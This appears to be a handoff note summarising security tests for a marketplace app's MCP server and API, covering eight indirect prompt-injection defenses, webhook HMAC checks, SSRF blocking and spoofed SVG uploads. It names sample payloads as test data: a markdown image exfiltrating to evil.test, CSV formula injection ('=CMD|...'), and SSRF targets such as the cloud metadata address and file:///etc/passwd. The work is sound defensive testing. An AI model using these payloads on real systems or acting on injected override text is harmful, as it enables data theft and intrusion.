# Handoff: P2-SEC-01 — MCP 8-Case Indirect Prompt-Injection Red-Team Suite & SSRF / Webhook HMAC Security

**Status:** COMPLETE  
**Completed:** 2026-12-22

## Deliverables Created

1. `mcp/test/security/red_team_injection.test.ts`
   - Covers all 8 indirect prompt-injection red-team defenses (`05 §10.5`) against `sanitizer.ts`, `dtoRedactor.ts`, `p2ReadTools.ts`, and `p2WriteTools.ts`:
     1. Hidden Unicode bidi override (`\u202E`, isolates, zero-width chars, BOM) stripping
     2. Markdown image exfiltration (`![x](https://evil.test/steal?...)`) rewriting to `[image omitted]`
     3. External URL redaction (`https://evil.test/phish` → `[external-url-redacted]`) while preserving `sellox.app`
     4. System-prompt override isolation inside `untrustedListingContent` + `_safetyNotice`
     5. CSV formula injection (`=CMD|...`, `+1`, `@SUM`, `-2`) escaping in `export_results` (`featureMcpWrites: true`)
     6. PII stripping (`phoneE164`, `email`, exact `location`, `boundary`, `RiskSignal.details`) via `redactDto` and end-to-end `get_listing`
     7. SSRF blocking (`169.254.169.254`, `127.0.0.1`, `10.0.0.1`, `file:///etc/passwd`) in `find_similar`
     8. Public write tools (`publish_listing`, `send_offer`, `ask_seller_question`) returning `APPROVAL_REQUIRED` (`isError: false`) instead of silent execution
2. `api/test/security/p2_webhooks_ssrf.test.ts`
   - Verifies missing, wrong-hex, and post-sign-tampered Razorpay HMAC signatures return `401` on `POST /v1/payments/webhook` and leave boost in `PENDING_PAYMENT`.
   - Verifies missing and invalid `X-Internal-Mcp-Token` headers return `401` on all four `/internal/mcp/*` routes without writing `AgentAction` rows.
   - Verifies direct SVG MIME, spoofed `image/jpeg` with XML/SVG body, spoofed `image/png` SVG data URI, and raw `image/svg+xml` uploads all return `415` on `POST /v1/search/image`.

## Verification

- `pnpm --filter @sellox/mcp test test/security/red_team_injection.test.ts` → **8/8 passed (exit 0)**
- `pnpm --filter @sellox/api test test/security/p2_webhooks_ssrf.test.ts` → **3/3 passed (exit 0)**

## Notes

- No production files modified. Did not touch `api/src/modules/index.ts`, `workers/src/index.ts`, or `app/lib/core/l10n/**`.
- API tests use `disableDefaultRoutes: true` so isolated mocked routes do not collide with the live module registrations in `api/src/modules/index.ts`.
